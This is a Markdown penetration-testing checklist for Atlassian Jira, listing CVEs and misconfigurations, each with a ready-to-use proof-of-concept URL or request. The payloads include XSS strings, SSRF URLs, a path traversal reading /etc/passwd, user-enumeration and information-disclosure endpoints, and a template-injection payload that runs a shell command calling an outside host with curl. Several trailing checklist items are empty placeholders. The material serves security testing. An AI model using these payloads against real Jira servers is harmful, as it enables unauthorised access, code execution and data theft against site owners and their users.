## Combined Checklist

- [ ] CVE-2017-9506 (SSRF)
```
Navigate to <JIRA_URL>/plugins/servlet/oauth/users/icon-uri?consumerUri=http://bing(.)com
```
- [ ] CVE-2018-5230 (XSS)
```
http://<JIRA>/pages/%3CIFRAME%20SRC%3D%22javascript%3Aalert%28%27XSS%27%29%22%3E.vm
```
- [ ] CVE-2018-20824 (XSS)
```
Navigate to <JIRA_URL>/plugins/servlet/Wallboard/?dashboardId=10000&dashboardId=10000&cyclePeriod=alert(document.domain)
```
- [ ] CVE-2019-3396 (Path Traversal)
```
POST /rest/tinymce/1/macro/preview HTTP/1.1
Host: JIRA
...

{"contentId":"1","macro":{"name":"widget","params":{"url":"https://www.viddler(.)com/v/23464dc5","width":"1000","height":"1000","_template":"file:///etc/passwd"},"body":""}}
```
- [ ] CVE-2019-3402 (XSS)
```
Navigate to <JIRA_URL>/secure/ConfigurePortalPages!default.jspa?view=search&searchOwnerUserName=%3Cscript%3Ealert(1)%3C/script%3E&Search=Search
```
- [ ] CVE-2019-3403 (User Enumeration)
```
Navigate to <Jira_URL>/rest/api/2/user/picker?query=<user_name_here> 
```
- [ ] CVE-2019-8442 (Sensitive Information Disclosure)
```
Navigate to <JIRA_URL>/s/thiscanbeanythingyouwant/_/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
```
- [ ] CVE-2019-8449 (User Information Disclosure)
```
Navigate to <JIRA_URL>/rest/api/latest/groupuserpicker?query=1&maxResults=50000&showAvatar=true
```
- [ ] CVE-2019-8451 (SSRF)
```
Navigate to <JIRA_URL>/plugins/servlet/gadgets/makeRequest?url=https://<host_name>:1337@example.com
```
- [ ] CVE-2019-11581 (SSTI)
```
a. Navigate to <JIRA_URL>/secure/ContactAdministrators!default.jspa
b. Try SSTI payload in subject and/or body:
$i18n.getClass().forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null).exec('curl http://xyz.burp(.)net').waitFor()
```
- [ ] CVE-2020-14178 (Project Key Enumeration)
```
a. Navigate to <JIRA_URL>/browse.<project_key>
b. Observe the error message on valid vs. invalid project key. Apart from the Enumeration, you can often get unauthenticated access to the project if the protections are not in place.
```
- [ ] CVE-2020-14179 (Sensitive Information Disclosure)
```
Navigate to <JIRA_URL>/secure/QueryComponent!Default.jspa
```
- [ ] CVE-2020-14181 (User Enumeration)
```
Navigate to <JIRA_URL>/secure/ViewUserHover.jspa?username=<uname>
```
- [ ] CVE-2020-36289 (Username Enumeration)
```
Navigate to <JIRA_URL>/secure/QueryComponentRendererValue!Default.jspa?assignee=user:admin
```
- [ ] CVE-2020-29453 - Pre-Auth Limited Arbitrary File Read
```
https://<JIRA>/s/1xqVb9EKKmXG4pzui1gHeg0yrna/_/%2e/META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml
```
- [ ] CVE-2020-36287 [Atlassian JIRA: Incorrect Authorization]
```
Link: https://site.com/secure/Dashboard.jspa
POC: https://site.com/rest/dashboards/1.0/10000/gadget/%7BID%7D/prefs
```
- [ ]  Service Desk Signup Available
```
https://<JIRA>/servicedesk/customer/user/signup
```
- [ ] jira-unauth-popular-filters
```
https://<JIRA>/secure/ManageFilters.jspa?filterView=popular
```
- [ ] jira-unauthenticated-dashboards
```
https://<JIRA>/rest/api/2/dashboard?maxResults=100
```
- [ ] Unauth Resolution
```
https://<JIRA>/rest/api/2/resolution
```
- [ ] Admin Project Dashboard Accessible
```
https://<JIRA>/rest/menu/latest/admin

```
- [ ] Unauth Project Group
```
https://<JIRA>/rest/api/2/projectCategory?maxResults=100
```
- [ ] Unauth Query Component Field
```
/secure/QueryComponents!Jql.jspa?jql=
https://<JIRA>/secure/QueryComponent!Jql.jspa?jql=

ref: https://jira.atlassian.com/browse/JRASERVER-72003
```
- [ ] Unauthenticated Popular Dashboard
```
https://<JIRA>/secure/ConfigurePortalPages!default.jspa?view=popular
```
- [ ] CVE-2019-3401 | Unauthenticated Popular Filters 
```
https://<JIRA>/secure/ManageFilters.jspa?filterView=search&Search=Search&filterView=search&sortColumn=favcount&sortAscending=false
```
- [ ] a
- [ ] a
- [ ] a
- [ ] a






Refs:
- [https://github.com/UGF0aWVudF9aZXJv/Atlassian-Jira-pentesting](https://github.com/UGF0aWVudF9aZXJv/Atlassian-Jira-pentesting)
- [https://github.com/Az0x7/vulnerability-Checklist/blob/main/Jire%20Vulnerability/jire.md](https://github.com/Az0x7/vulnerability-Checklist/blob/main/Jire%20Vulnerability/jire.md)
- [https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md](https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md)
- [https://github.com/sushantdhopat/JIRA_testing](https://github.com/sushantdhopat/JIRA_testing)
- [https://github.com/Faizee-Asad/JIRA-Vulnerabilities](https://github.com/Faizee-Asad/JIRA-Vulnerabilities)